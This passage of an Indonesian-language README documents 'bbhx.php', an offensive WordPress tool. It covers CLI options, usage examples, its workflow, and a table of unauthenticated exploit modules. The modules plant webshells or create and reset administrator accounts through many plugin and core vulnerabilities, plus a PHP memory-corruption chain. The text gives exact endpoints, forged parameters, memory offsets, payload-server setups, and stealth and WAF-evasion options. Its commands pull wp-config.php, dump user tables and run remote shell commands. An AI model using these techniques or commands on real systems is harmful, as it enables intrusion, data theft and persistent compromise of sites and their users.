| `--pe-alt` | Kalau versi > 4.2.1 (udah ditambal): coba upload biasa pakai ekstensi PHP alternatif (`php8`/`php9`/`php10`) yang mungkin diizinkan `file_types` admin. |
| `--ap-url URL` | Payload server manual buat modul ActivityPub. Default: bbhx nyalain server sendiri (`php -S`, port 8080/80) — target harus bisa nge-reach mesin bbhx. URL = base; modul nge-append `/p/<n>`. Server user harus serve payload polyglot WebP+PHP + header `Content-Disposition` yg sama. |
| `--wpr-url URL` | Payload server manual buat modul WP Rocket (default: bbhx nyalain server TLS sendiri di port 443/8080/80). URL = base; server user harus serve `/p.css` (CSS `body{background:url(https://<host>/<shell>)`}) + `/<shell>` (payload PHP) lewat HTTPS. |
| `--profile NAMA` | `php2shell`: pilih profil exact-build manual (default: auto dari versi PHP + Apache; cuma `php-8.4.26-mod-php-trixie-amd64` yang didukung). |
| `--workers N` | `php2shell`: MaxRequestWorkers prefork target untuk worker pinning (default `150` → 149 holder; `1` = tanpa pin, buat lab single-worker). |
| `--retries N` | `php2shell`: jumlah percobaan chain penuh (default `3`). |
| `--probe` | `php2shell`: berhenti setelah A1 + B1 leak berhasil (tanpa A2/B2, tanpa RCE). |
| `--fetch URL` | `php2shell`: URL diisi command (`--cmd`) sebagai bukti eksekusi; bbhx ambil baseline sebelum chain lalu verifikasi sesudahnya (code 200, body non-kosong, beda dari baseline). Tanpa `--fetch` hasil selalu `ok=false` (blind). |
| `--zif-offset HEX` | `php2shell`: override offset `zif_system` (kalibrasi manual; ditandai di output). |
| `--dtor-offset HEX` | `php2shell`: override offset `zval_ptr_dtor` (kalibrasi manual). |
| `--htdata-offset HEX` | `php2shell`: override offset fake HashTable di main chunk (default dari profil `0xF8398`). |
| `--json` | Output **satu dokumen JSON seragam** di stdout (buat dipipe ke `jq` / tool lain): `{tool, ok, action, lane, target, error, elapsed_ms, http, ...data action}`. Diemit lewat shutdown function, jadi action yang gagal / exit awal (validasi, `panel` tanpa shell, lane error, proxy invalid, fatal) tetap ngeluarin JSON dengan `ok=false` + `error`. `ok=false` → exit 1. Log debug ke stderr. |
| `--no-color` | Matiin warna ANSI. |
| `--debug` | Log debug ke stderr (`[dbg] ...`). |
| `-h, --help` | Bantuan. |

---

## Contoh pemakaian

```bash
# recon biasa
php bbhx.php -u http://target.local

# WordPress di subfolder
php bbhx.php -u http://target.local --path /blog

# scan vuln aja
php bbhx.php -u http://target.local vuln

# enum plugin + theme + user + uploads
php bbhx.php -u http://target.local enum

# brute dari wordlist
php bbhx.php -u http://target.local brute -U admin,editor -P @wordlist.txt

# brute pakai password umum bawaan (user admin)
php bbhx.php -u http://target.local brute -U admin

# cari & pasang webshell tanpa kredensial (plugin unauth) atau dengan kredensial
php bbhx.php -u http://target.local shell
php bbhx.php -u http://target.local shell -U admin -P admin123

# sekali jalan: scan + shell
php bbhx.php -u http://target.local exploit -U admin -P @pass.txt

# nama file shell custom
php bbhx.php -u http://target.local exploit --shell-name rahasia.php

# eksekusi command pakai shell dari cache (kalau belum ada, otomatis cari dulu)
php bbhx.php -u http://target.local cmd --cmd "whoami"
php bbhx.php -u http://target.local cmd --cmd "id; uname -a"

# pakai shell yang udah ketemu manual
php bbhx.php -u http://target.local cmd --shell-url "http://target.local/wp-content/uploads/simple-file-list/bbhxabc123.php" --cmd "ls -la"

# shell v4: panel ber-kunci + info + file manager + DB/dump + aksi WP lengkap (butuh payload v4; shell lama -> upgrade / pasang ulang)
php bbhx.php -u http://target.local panel
php bbhx.php -u http://target.local info
php bbhx.php -u http://target.local ls --dir /var/www/html/wp-content
php bbhx.php -u http://target.local sql --sql "SELECT user_login,user_email FROM wp_users"
php bbhx.php -u http://target.local pull --remote /var/www/html/wp-config.php --out wp-config.php
php bbhx.php -u http://target.local push --local shell.php --remote /var/www/html/wp-content/uploads/x.php
php bbhx.php -u http://target.local cmd --cmd "id" --cwd /var/www/html
php bbhx.php -u http://target.local dump --out db.sql
php bbhx.php -u http://target.local dump --tables wp_users,wp_usermeta --out users.sql
php bbhx.php -u http://target.local wpadmin --wp-user bbhx_admin --wp-pass 'S3cret!pass'
php bbhx.php -u http://target.local wpusers
php bbhx.php -u http://target.local wpuserdel --wp-user bbhx_admin --reassign 1
php bbhx.php -u http://target.local wpplugins
php bbhx.php -u http://target.local wpplugin --op activate --plugin hello.php
php bbhx.php -u http://target.local wpplugin --op upload --local my-plugin.zip
php bbhx.php -u http://target.local wpthemes
php bbhx.php -u http://target.local wpposts --type page --status any --limit 20
php bbhx.php -u http://target.local wppost --op create --title "Hello" --content "isi" --status draft
php bbhx.php -u http://target.local wppost --op delete --id 42
php bbhx.php -u http://target.local wpconfig
php bbhx.php -u http://target.local wpconfig --set WP_DEBUG=false
php bbhx.php -u http://target.local wpconfig --restore
php bbhx.php -u http://target.local wpcli --cmd "plugin list"
php bbhx.php -u http://target.local upgrade            # shell lama di target -> v4 (kunci baru, state ikut diupdate)
php bbhx.php -u http://target.local panel --key k1234abcd5678ef90   # kalau URL shell gak ada di state

# ActivityPub (CVE-2026-131965): payload server otomatis (bbhx nyalain php -S di port 8080/80)
php bbhx.php -u http://target.local shell
# atau payload server manual (target gak bisa balik ke mesin bbhx, mis. NAT)
php bbhx.php -u http://target.local shell --ap-url https://payload.example.com

# WP Rocket (CVE-2026-125812): payload server TLS otomatis (port 443/8080/80)
php bbhx.php -u http://target.local shell
# atau server HTTPS manual yang serve /p.css + /<shell>
php bbhx.php -u http://target.local shell --wpr-url https://payload.example.com

# php2shell (CVE-2026-109618/109619, lane core/PHP): cuma build exact php:8.4.26-apache (prefork 150)
php bbhx.php -u http://target.local php2shell --probe                 # gate + A1 + B1 leak doang
php bbhx.php -u http://target.local php2shell --retries 5 --cmd "id>/var/www/html/p1" --fetch /p1
php bbhx.php -u http://target.local php2shell --workers 1             # lab single-worker (tanpa pin)
php bbhx.php -u http://target.local php2shell --profile php-8.4.26-mod-php-trixie-amd64 --force

# output JSON murni (seragam utk semua action, termasuk yang gagal / exit awal)
php bbhx.php wp -u http://target.local enum --json > enum.json
php bbhx.php wp -u http://target.local cmd --cmd "whoami" --json

# lewat proxy + stealth (jeda acak, rate limit, rotasi UA, header browser)
php bbhx.php wp -u http://target.local scan --proxy socks5://127.0.0.1:1080 --stealth --json
php bbhx.php wp -u http://target.local stack --proxy http://user:pass@127.0.0.1:8080 --delay 200 --jitter 500 --rate 2
php bbhx.php wp -u http://target.local scan --proxies proxies.txt --stealth --waf-retries 3 --waf-backoff 800 --json
php bbhx.php wp -u http://target.local brute -U admin -P @pass.txt --rotate-ua --delay 300 --jitter 700

# debug kalau ada yang gagal
php bbhx.php -u http://target.local shell --debug

# tes internal tool
php bbhx.php selftest
```

> Command di Windows: kalau `cmd` isinya ada `;` dan `&`, di PowerShell pakai tanda kutip:
> `php bbhx.php -u http://127.0.0.1:8080 cmd --cmd "echo halo; ver"`

---

## Alur kerja "bbhx"

1. **Recon** — deteksi WordPress (meta generator / RSS / `readme.html`), plugin + versi (probe `readme.txt` → `changelog.txt`/`release_log.txt` → file utama plugin; penanda statis + file utama `.php` cuma dihitung kalau code 200), theme, user (`wp-json /wp/v2/users`, redirect `/author/<slug>`, atau body class `author-<slug>` di `/?author=N`), uploads, cek umum.
2. **Vuln match** — plugin + versi dicocokkan ke `vuln_db()`; temuan umum: xmlrpc aktif, wp-json aktif, user enum, `debug.log` bocor, backup `wp-config` bocor, file manager terdeteksi.
3. **Auth** (kalau ada `-U/-P`) — coba login (di `brute` pakai `xmlrpc.php` `system.multicall`, fallback `wp-login.php`; di `shell` pakai `wp-login.php` + cookie jar temp).
4. **Acquire shell** (`acquire_shell()`), urutan strateginya:
   1. **Cache** — shell lama di state file masih hidup? pakai itu.
   2. **elFinder unauth (wp-file-manager ≤ 6.8, CVE-2020-25213)** — `cmd=open` ke `wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php` buat dapet `cwd.hash` + `cwd.url`, lalu `cmd=upload` ke root volume (`lib/files/`). Fallback bikin subfolder `bbhx` via `cmd=mkdir`.
   3. **Plugin unauth lain** (semua tanpa kredensial, dicoba kalau plugin terdeteksi): `simple-file-list` ≤ 4.2.2, `revslider` ≤ 3.0.95, `wp-symposium` ≤ 14.11, `pro-elements` / `elementor-pro` ≤ 4.2.1, `forminator` ≤ 1.56.1, `ninja-forms-uploads` ≤ 3.3.26, `activitypub` ≤ 9.4.3, `gravityforms` (semua versi; `.php` cuma mendarat kalau gate mimes lolos), `wp-rocket` ≤ 3.24.1, `locateandfilter` ≤ 1.7.1 (tiga terakhir butuh **payload server** bbhx — ActivityPub `php -S`, WP Rocket TLS; locateandfilter cuma butuh target Linux; lihat Catatan per modul). Detail di [Modul unauth](#modul-unauth-tanpa-kredensial).
   3a. **WordPress core `wp2shell` (CVE-2026-63030 + CVE-2026-60137)** — kalau versi WP 6.9.0–6.9.4 atau 7.0.0–7.0.1: REST batch desync + blind SQLi `author__not_in` → baca prefix/admin ID → seed 4 `oembed_cache` → forge 7 row changeset/parent cycle → `parse_request` re-entry sebagai admin → `POST /wp/v2/users` → **bikin user administrator baru** tanpa login. Kredensialnya dipakai di tahap login berikutnya.
   3b. **ACF Extended ≤ 0.9.1.1 (CVE-2025-13486)** — cari halaman yang bocorin nonce `acf.data` → `POST admin-ajax.php` `form[render]=wp_insert_user` → **bikin user administrator baru** tanpa login. Kredensialnya dipakai di tahap login berikutnya (jadi bukan shell langsung).
   3c. **The Events Calendar ≤ 6.17.3 (CVE-2026-78006/78159)** — komentar anonymous di halaman event isinya block `wp:legacy-widget` → moderation-preview → `do_blocks()` + forged `wp_hash` → gadget `Lazy_Post_Collection` (`array_map('wp_update_user', ...)`) / callable `classes` map → **reset password admin** tanpa login. Kredensialnya (admin + password hasil reset) dipakai di tahap login berikutnya.
   4. **Login** (kredensial `-U/-P` atau akun admin hasil wp2shell / ACF Extended / The Events Calendar), lalu coba berurutan:
      - **REST media upload** — `POST /?rest_route=/wp/v2/media` + `X-WP-Nonce` (normalnya ditolak WP karena mime `.php` gak diizinkan; tetap dicoba kalau-kalau ada filter mime).
      - **Plugin zip upload** — zip plugin `bbhxshell` lewat `plugin-install.php?tab=upload` → `update.php?action=upload-plugin` → shell di `wp-content/plugins/bbhxshell/bbhxshell.php`.
      - **Theme editor** — `theme-editor.php`: inject snippet shell setelah `<?php`. **Tema non-aktif dicoba dulu** (lebih aman + gak kena loopback check WP).
      - **Plugin editor** — `plugin-editor.php`: sama, inject snippet ke file plugin utama. **Plugin non-aktif dulu** (urut dari halaman editor paling kecil; file > 700 KB di-skip), baru plugin aktif.
   5. Tiap kandidat diverifikasi `verify_shell()`: aksi `?bbhx=php&c=<base64>` yang `echo` token acak `BBHX_OK_<hex>` (token gak ada di URL, jadi halaman 404/soft-404 yang mantulin query gak lolos); fallback shell lama: `GET <shell>?bbhx=echo+BBHX_OK` dengan body polos.
5. **Eksekusi** — `cmd` manggil `<shell>?bbhx=<urlencoded command>` (+ `&cwd=` kalau `--cwd`), output dikembalikan apa adanya lalu di-`rtrim`. Shell v3 nambah aksi bawaan (`panel` ber-kunci `k`, `info`, `ls`, `read`, `write`, `upload`, `download`, `rm`, `mkdir`, `rename`, `chmod`, `find`, `sql`, `dump`, `wpadmin`, `wpplugins`, `wpcli`, `php`, `persist`, `selfdestruct`, `cmd`) yang dipanggil CLI lewat `shell_url_action()`; state nyimpen `shell.key` + `shell.sv` buat panel/upgrade.

---

## Modul unauth (tanpa kredensial)

Semua plugin di `vuln_db()` punya jalur unauth yang dicoba `acquire_shell()` **sebelum** jalur login. Jadi `shell` / `exploit` / `cmd` tanpa `-U/-P` bisa dapet shell kalau pluginnya ada. Tiap kandidat shell diverifikasi `verify_shell()` (aksi `php` + token acak yang gak ada di URL; lihat v3.6.1 — soft-404 host gak bikin false positive lagi). Pengecualian: **wp2shell** (core), `acf-extended`, dan `the-events-calendar` gak upload shell langsung — semuanya **bikin/reset akun administrator** dulu (auth bypass), lalu akun itu dipakai di tahap login + pasang shell.

| Plugin / target | Rentan | CVE | Endpoint | Shell mendarat di |
|---|---|---|---|---|
| **PHP core (`php2shell`)** (lane core/PHP, action `php2shell`) | PHP < 8.2.35 / < 8.3.36 / < 8.4.27 / < 8.5.12 (8.6+ aman); profil cuma `php:8.4.26-apache` amd64 | CVE-2026-109618 + CVE-2026-109619 | `POST /index.php` multipart chunked A1 (OOM) → B1 (OOB leak) → A2/B2 (fake `zend_reference` + HashTable `pDestructor=zif_system`) | **bukan file shell:** `zif_system(<--cmd>)` di worker Apache (bukti via `--fetch URL`); lift ke file shell terserah operator |
| **WordPress core (`wp2shell`)** | 6.9.0–6.9.4, 7.0.0–7.0.1 (fixed 6.9.5/7.0.2) | CVE-2026-63030 + CVE-2026-60137 | `POST /wp-json/batch/v1` atau `/?rest_route=/batch/v1` — outer/inner batch desync → SQLi `author_exclude` → UNION 23 kolom `wp_posts` → seed 4 `oembed_cache` → forge changeset + parent cycle → `parse_request` re-entry admin → `POST /wp/v2/users` | **bukan shell:** bikin administrator `wp_svc_<8hex>`; login → plugin zip upload → `wp-content/plugins/bbhxshell/bbhxshell.php` |
| `wp-file-manager` | ≤ 6.8 | CVE-2020-25213 | `wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php` (elFinder `cmd=open` → `cmd=upload`) | `wp-content/plugins/wp-file-manager/lib/files/<shell>` |
| `simple-file-list` | ≤ 4.2.2 | CVE-2020-36847 | `wp-content/plugins/simple-file-list/ee-upload-engine.php` (upload `.png`) → `ee-file-engine.php` (rename ke `.php`) | `wp-content/uploads/simple-file-list/<nama-random>.php` |
| `revslider` | ≤ 3.0.95 | CVE-2014-9735 | `wp-admin/admin-ajax.php` → `action=revslider_ajax_action`, `client_action=update_plugin`, `update_file=@zip` | `wp-content/plugins/revslider/temp/update_extract/revslider/<shell>` |
| `wp-symposium` | ≤ 14.11 | CVE-2014-10021 | `wp-content/plugins/wp-symposium/server/php/index.php` (atau `mobile-files/server/php/index.php`) multipart `uploader_uid`, `uploader_dir`, `uploader_url`, `files[]` | `wp-content/plugins/wp-symposium/server/php/<rand>/<shell>` (cwd = folder script) atau `/<rand>/<shell>` (cwd = docroot / folder induk WP; lihat `wps_candidates()`) |
| `pro-elements` | ≤ 4.2.1 | CVE-2026-32475 | `wp-admin/admin-ajax.php` → `action=elementor_pro_forms_send_form` + multipart `form_fields[<field>][0]` (file kosong) & `[1]` (payload) | `wp-content/uploads/elementor/forms/<uniqid>.php` |
| `elementor-pro` | ≤ 4.2.1 | CVE-2026-32475 | sama kayak `pro-elements` (plugin Elementor Pro asli) | `wp-content/uploads/elementor/forms/<uniqid>.php` |
| `forminator` | ≤ 1.56.1 | CVE-2026-15748 | `wp-admin/admin-ajax.php` → `action=forminator_submit_form_custom-forms`, forged record di field Select (`return=1`, `field_type=upload`, `field_array[additional-type]=ph(p)|text/x-php`) + upload payload | `wp-content/uploads/forminator/<form_id>_<wp_hash>/uploads/<random12>-<shell>.php` (URL dicari via REST media) |
| `ninja-forms-uploads` | ≤ 3.3.26 | CVE-2026-0740 | `wp-admin/admin-ajax.php` → `action=nf_fu_get_new_nonce` (field_id random) lalu `action=nf_fu_upload` multipart file `image.jpg` + parameter `image_jpg=<nama tujuan>` | ≤ 3.3.24: `wp-content/<shell>.php` (traversal `../../../`); 3.3.25/3.3.26: `wp-content/uploads/ninja-forms/tmp/<shell>.phtml` / `.pht` |
| `acf-extended` | 0.9.0.5 – 0.9.1.1 | CVE-2025-13486 | halaman form ACF → nonce `acf.data` → `wp-admin/admin-ajax.php` `action=acfe/form/render_form_ajax`, `form[render]=wp_insert_user` + `form[user_login/user_email/user_pass/role]` | **bukan shell:** bikin user administrator `bbhx_<hex>`; login → plugin zip upload → `wp-content/plugins/bbhxshell/bbhxshell.php` |
| `the-events-calendar` | ≤ 6.17.3 | CVE-2026-78006 / 78159 | komentar di halaman event → block `wp:legacy-widget` (`idBase: tribe-widget-events-list`) → `wp-comments-post.php` → moderation-preview → gadget `Lazy_Post_Collection::__unserialize` (`array_map(callback, ids)`) / callable `classes` map → `wp_update_user` | **bukan shell:** reset password admin (ID 1–3) → login → plugin zip upload → `wp-content/plugins/bbhxshell/bbhxshell.php` |
| `activitypub` | ≤ 9.4.3 | CVE-2026-131965 | komentar block `wp:activitypub/emoji` → `wp-comments-post.php` → moderation-preview → remote media cache; payload server bbhx (php -S) serve polyglot WebP+PHP dgn `Content-Disposition` nama `<n a's>.php` — rename `.webp` (n+5 char) gagal → ekstensi `.php` nyangkut | `wp-content/uploads/activitypub/emoji/<host payload>/<md5(path)>.php` (shell langsung, tanpa login; butuh post komentar open + payload server ke-reach target / `--ap-url`) |
| `gravityforms` | ≤ 3.2.1 (19513+118130) / ≤ 3.2.2 (121566); dicoba semua versi | CVE-2026-19513, CVE-2026-121566, CVE-2026-118130 | (a) **upload_tmp_file**: form dgn field File Upload **hidden** (`gfield_visibility_hidden`) + allow-list ekstensi punya **segmen kosong** (`Accepted file types: jpg, ,`) → sync multipart `input_<field>` nama mentah `<base>.php?.` + required field dikosongkan → `gform_uploaded_files` di response re-render bocorin `temp_filename` → probe `.../gravity_forms/<form>-<wp_hash>/tmp/<temp>.php`. (b) form File Upload biasa: async multifile `/?gf_page=<slug>` (nonce + `data-settings` plupload) **atau** sync submit `gform_submit` + `input_<field>=@payload`; rung ekstensi disaring gate field/versi. (c) **copy_post_image**: form post dgn field **post_image** → sync multipart `input_<post_image>=@shell.php` → `create_post`→`media_handle_upload`→`copy_post_image` nge-copy ke media dir tanpa validasi ekstensi; oracle `wp_hash()` admin-ajax + REST v1 default key (`gf_oracle_keys`/`gf_rest_signed_url`) | async: `.../gravity_forms/<form>-<wp_hash>/tmp/gf_<rand>.<ext>`; sync: `.../<form>-<wp_hash>/<y>/<m>/<nama>.<ext>`; upload_tmp_file: `.../<form>-<wp_hash>/tmp/<temp>.php` (langsung RCE, tanpa mimes); copy_post_image: `wp-content/uploads/<Y>/<M>/<nama>.<ext>` (eksekusi PHP cuma kalau mimes/finfo/handler lolos — `.php` butuh site allow php; selainya polyglot image statis, dilaporkan jujur) |
| `wp-rocket` | ≤ 3.24.1 | CVE-2026-125812 | beacon `action=rocket_beacon` (nopriv) `results={"preload_fonts":[cssUrl]}` → Host Fonts Locally download CSS + font dari payload server TLS bbhx | `wp-content/cache/fonts/<blogid>/google-fonts/fonts/<shell>` (shell langsung; butuh `auto_preload_fonts` + `host_fonts_locally` ON + payload server ke-reach target / `--wpr-url`) |
| `locateandfilter` | ≤ 1.7.1 | CVE-2026-116625 | `POST wp-content/plugins/locateandfilter/admin/partials/locate-and-filter-preview.php` (`locate-anything-marker-symbol` = payload PHP) → `POST wp-admin/admin-ajax.php?action=getMarkers` (`map_id=preview`, `0`/`1` base64 path+isi shell) → `get_local_file_contents()` nge-include `uploads/locateandfilter-cache/cache-preview.json` | `wp-content/uploads/<shell>` (shell langsung; **target Linux**, plugin aktif, uploads writable) |
| `ics-calendar` | ≤ 12.3.2 | belum ada (fixed 12.4.0) | **bukan shell** — action CLI `ics`: `POST wp-admin/admin-ajax.php` `action=r34ics_ajax` (nopriv) + `js_args[args][title/view/url/...]` → args mentah dipakai `display_calendar()` (feed ICS external/SSRF, konten attacker); `print=true&ajax_key=<hex>` → nimpa opsi `r34ics_ajax_args_<hex>` | — (args injection/SSRF/opsi) |
| `flozen-theme` (tema) | ≤ 1.5.0 (fixed 1.5.1) | CVE-2025-49071 | **tema aktif** — `POST wp-admin/admin-ajax.php` `action=wp_handle_upload` + multipart `zip_packet_font=@<8hex>.zip` (application/zip) → handler `flozen_add_new_custom_font()` unzip ke `uploads/nasa-custom-fonts/<nama arsip>/` tanpa filter ekstensi | `wp-content/uploads/nasa-custom-fonts/<dir>/<shell>` (shell langsung) |
| `zella-theme` (tema) | ≤ 2.6.2 (fixed 2.6.3) | CVE-2026-75873 | **tema aktif** — endpoint + field sama (`action=wp_handle_upload`, `zip_packet_font`), font upload action tanpa capability/nonce → unzip ke `uploads/nasa-custom-fonts/<nama arsip>/` | `wp-content/uploads/nasa-custom-fonts/<dir>/<shell>` (shell langsung) |

### Catatan per modul

#### php2shell (lane core/PHP — bukan plugin)

- **Gate**: `p2s_gate()` fingerprint versi PHP dari header (`X-Powered-By` / `Server` / fallback `stack_fp`) lalu cocokkan ke `vuln_db()['stack']['php']`; versi safe ditolak kecuali `--force`. Profil dipilih `p2s_pick_profile()` dari versi PHP + `Server` (Apache) + versi build; yang didukung cuma **`php-8.4.26-mod-php-trixie-amd64`** (stock `php:8.4.26-apache`, sha256 `libphp.so` `51663cf883b1…`). Build lain (bookworm/legacy/FPM/8.3.33 leak-only/aarch64) cuma muncul di katalog sebagai info dan ditolak.
- **Prasyarat target**: Apache **mod_php prefork** (`MaxRequestWorkers 150`, `--workers` sesuai), Debian trixie amd64, `display_errors=Off`, `memory_limit=128M`, `post_max_size=8M` (di-bypass pakai chunked), `session.upload_progress.enabled=On` + `cleanup=On`.
- **Chain**: pin 149 koneksi POST parsial → warm → A1 (multipart chunked ~62 MB: progress `k` + 860 nested file depth-64 + 14 filler + 78 big + 20 burner; OOM di END-cleanup → HTTP 500) → B1 (chunked ~33 MB `LEAK_SPEC` 14×G:511 + G:400 + G:511 + X:900; OOB read → `Set-Cookie PHPSESSID` ~819 KB) → parse leak (`zval_ptr_dtor` paling umum, `libphp = zdtor - 0x65eb60`, bucket 2 MiB, delta `0x1A00000..0x1F00000`, target main count 87) → A2 (plain, 880 nested + 115 filler) → B2 (plain, spray 384 B `zend_reference` tiap 32 B + fake HashTable `pDestructor=zif_system`, `argc=1`, arg string `--cmd`) → bukti `--fetch URL` (polling ±5 s, code 200, non-kosong, beda dari baseline; baseline diambil sebelum chain).
- **Keterbatasan jujur**: scanner pointer di `p2s_parse_leak()` terima rentang `0x600000000000..0x800000000000` (x86_64 kanonik user-space; perlu karena kernel dengan `mmap_rnd_bits=32` seperti WSL2 menaruh heap/libphp di 0x72..–0x79.., kernel standar `mmap_rnd_bits=28` di 0x7f..). Kalau leak/delta/proof gagal, `cmd_php2shell` lapor gagal (`ok=false`, exit 1) setelah `--retries`. Offset exact-build: build beda = salah alamat → biasanya crash worker, bukan RCE (gate gak bisa verifikasi sha256 libphp dari remote, hanya versi PHP + Server). Tanpa `--fetch` output `ok=false` + warning blind. `--probe` berhenti setelah leak. Override offset (`--zif-offset` dkk) ditandai "offset override" di output. Belum diuji: HTTP/2, target di balik proxy yang mengubah/memecah body chunked, PostgreSQL/worker lain yang berbagi port, aarch64.

- **wp-file-manager (CVE-2020-25213)** — root volume elFinder = `lib/files/` (bukan `uploads/`). Versi 8.x udah ditutup: `connector.minimal.php` 404, upload cuma lewat `admin-ajax` + nonce + `manage_options`.
- **simple-file-list (CVE-2020-36847)** — butuh plugin **aktif** dan folder `wp-content/uploads/simple-file-list/` udah ada (dibuat plugin saat shortcode/list-nya dibuka). Shell diupload sebagai `<name>.png` (lolos whitelist ekstensi) dengan token `md5('unique_salt' . timestamp)`, lalu di-rename lewat `ee-file-engine.php` (`eeFileAction=Rename|<name>.php`) — fungsi rename gak cek ekstensi. Nama file random `bbhx<hex>`. Kalau admin ganti upload dir dari default, modul gagal (path default di-hard-code).
- **revslider (CVE-2014-9735)** — butuh plugin **aktif** (hook `wp_ajax_nopriv_revslider_ajax_action`). Zip sengaja cuma berisi `revslider/<shell>` (tanpa `revslider.php`) supaya plugin asli gak ketimpa; handler `updatePlugin()` udah terlanjur ekstrak zip ke `temp/update_extract/` sebelum validasi folder, jadi shell tetap mendarat walau respons abis itu error "Wrong update extracted folder". Respons dianggap sukses kalau body memuat `Update in progress`. Versi patched (≥ 3.0.96) → `admin-ajax.php` balas `0` karena hook nopriv udah dicabut.
- **wp-symposium (CVE-2014-10021)** — plugin **gak harus aktif**; cukup file plugin ada di `wp-content/plugins/wp-symposium/`. Multipart dikirim ke `server/php/index.php` dengan `uploader_dir=./<rand>/` — **wajib folder random baru**, karena `UploadHandler` manggil `recursive_remove_directory($upload_dir)` dan bakal ngapus isi folder kalau lo pakai folder yang udah ada (mis. `./`). `upload_dir` relatif ikut cwd PHP: kalau cwd = folder script (umum di Apache/php-fpm) shell ada di `.../server/php/<rand>/<shell>`; kalau cwd = docroot shell ada di `/<rand>/<shell>`; kalau cwd = folder induk WP (WP di `/blog`) shell ada di `<origin>/<rand>/<shell>`. Tool verifikasi semua kandidat dari `wps_candidates()` (folder script, root host, ancestor base, `wp-admin/`, `wp-content/`, `plugins/`, folder plugin, `server/`, `uploads/`) + field `url` dari response JSON handler, pakai `verify_shell()` yang baru (token acak, anti soft-404). Catatan: kalau dibuka di browser tanpa query, shell v4 balas body kosong — halaman "Halaman ini tidak ada…" berarti itu halaman 404 host (URL gak ketemu).
- **pro-elements / elementor-pro (CVE-2026-32475)** — detail paling banyak, baca dulu:
  - **Syarat target**: (1) plugin `pro-elements` / `elementor-pro` **≤ 4.2.1** (patched di 4.2.2: `return` jadi `continue`), (2) ada halaman published yang punya **widget Form** Elementor, (3) field **File Upload** di form itu **non-required** (`required` bikin `validation()` tambah error "No file was uploaded." dan return sebelum payload diproses).
  - **Yang dikirim**: `POST /wp-admin/admin-ajax.php` (tanpa nonce, hook nopriv) dgn `action=elementor_pro_forms_send_form`, `post_id`, `form_id`, `queried_id`, `referrer`, field lain diisi nilai dummy heuristik (email/number/date/dll, field hidden & pilihan ikut bawaan), plus field upload: `[0]` = part dengan `filename=""` (PHP jadiin `UPLOAD_ERR_NO_FILE`, dikirim pakai `CURLStringFile` — butuh PHP 8.1+) dan `[1]` = payload `bbhx.php`.
  - **Kenapa jalan**: `validation()` loop semua file di field; pas ketemu file kosong (non-required) dia `return` — bukan `continue` — jadi file payload di index berikutnya gak pernah divalidasi (ekstensi `.php` yang di-blacklist lolos), tapi `process_field()` tetep nge-skip yg error dan nge-move yg payload.
  - **Nama file**: `uniqid() . '.' . ext` (13 hex: 8 hex detik + 5 hex mikrodetik), `wp_unique_filename()` kalau bentrok → **gak bisa dikontrol**. Solusinya timing brute-force:
    - `uniqid()` dipanggil saat `process_field()` → selalu terjadi **sebelum** response diterima client. Jadi probe kandidat nama file dimulai **mundur dari waktu response diterima** (`T1 - 1ms`); kandidat yg ketemu = waktu yg cocok sama `uniqid()`.
    - Biaya = (sisa kerja server setelah `uniqid()` + perjalanan balik network). Di lab: ~8.700 probe ≈ 8 dtk pada ~1.100 req/s. Di target remote lebih lambat (RTT) — makanya ada `--pe-max`, `--pe-conc`, `--pe-time`.
    - Fase cadangan: kalau form punya action lambat setelah upload (mis. email SMTP, bikin `T1` jauh di belakang `uniqid()`), tool juga nyoba sekitar estimasi `T0 + durasi request kalibrasi` (request kalibrasi = payload tanpa file kosong → ditolak "This file type is not allowed." → durasinya dipakai buat estimasi).
    - Probe di-hit kalau body respons memuat token acak (aksi `php` + `echo` token, token gak ada di URL) → shell tereksekusi, atau penanda source (`bbhx webshell` → file ada tapi server gak mengeksekusi).
  - **Versi > 4.2.1 (patched)**: modul langsung bilang "sudah ditambal" dan nyaranin kredensial. Kalau dipaksa (`--pe-alt`), tool coba upload biasa pakai ekstensi PHP alternatif `php8`/`php9`/`php10` — cuma lolos kalau admin nyantumin ekstensi itu di `file_types` field; seringnya **ke-upload tapi gak dieksekusi** server sebagai PHP (di `php -S` cuma `.php` yg dieksekusi). Jujur di output, gak dibesarin.
  - **Hasil probe / upload path**: shell selalu mendarat di `wp-content/uploads/elementor/forms/` (dibuat plugin saat upload pertama). Kalau `wp_upload_dir()` site-nya di-alias (mis. `/storage/`), file tetap di path itu; tool pakai URL default `/wp-content/uploads/elementor/forms/`.
  - **Server yang nge-blok `.php` di `wp-content`** (mis. nginx + WordOps deny rule): file shell upload bakal dibalas `403` (bukan dieksekusi) → modul lapor "file ketemu TAPI tidak dieksekusi" atau "nama file tidak ketemu". Itu perilaku server, bukan bug tool.
- **forminator (CVE-2026-15748)** — modul unauth untuk Forminator custom form ≤ 1.56.1:
  - **Syarat target**: plugin Forminator **≤ 1.56.1** (patched 1.56.2: blocklist ekstensi + validasi record diperketat), ada halaman published berisi form custom Forminator dengan field **Upload** (single/non-AJAX lebih aman; multiple+AJAX di-skip sistem) dan field **Select** (`select-N`, non-multiple) buat carrier forged record. Field required lain otomatis diisi dummy; kalau ada captcha, submit ditolak dan modul lapor alasan dari respons.
  - **Yang dikirim**: `POST /wp-admin/admin-ajax.php` multipart. Field Select carrier diganti array forged: `return=1`, `name=bbhxpwn`, `field_type=upload`, `field_array[element_id]=bbhxpwn`, `field_array[file-type]=single`, `field_array[upload-method]=single`, `field_array[custom-files]=1`, `field_array[filetypes][0]=jpg`, `field_array[additional-type]=ph(p)|text/x-php`, `field_array[use_library]=1`. Field Upload asli diisi PNG 1×1 valid (`upload-1=placeholder.png`) supaya `has_upload=true`; payload shell dikirim di field `bbhxpwn` (`filename=<shell>.php`).
  - **Kenapa lolos**: di 1.56.1, `set_field_data()` menerima array `return` dari Select tanpa sanitasi/validasi biasa, lalu `process_uploads()` memprosesnya sebagai field upload dgn `field_array` dari kita. Key `ph(p)` di `additional-type` dibaca `wp_check_filetype()` sebagai regex → `.php` dianggap cocok, sementara daftar blokir ekstensi belum memecah `|` dgn benar.
  - **Nama file & URL**: nama file = `<12 karakter random>-<shell>.php` di `wp-content/uploads/forminator/<form_id>_<wp_hash(form_id)>/uploads/` — gak bisa ditebak. Karena `use_library=1`, Forminator bikin attachment (`wp_insert_attachment`), jadi URL dicari lewat REST media (`/wp-json/wp/v2/media?search=<basename>` atau `/?rest_route=/wp/v2/media&search=<basename>`), lalu diverifikasi `?bbhx=echo BBHX_OK`. Kalau REST media diblok atau form pakai field payment (upload masuk folder tmp, bukan attachment), modul jujur bilang file gak ketemu.
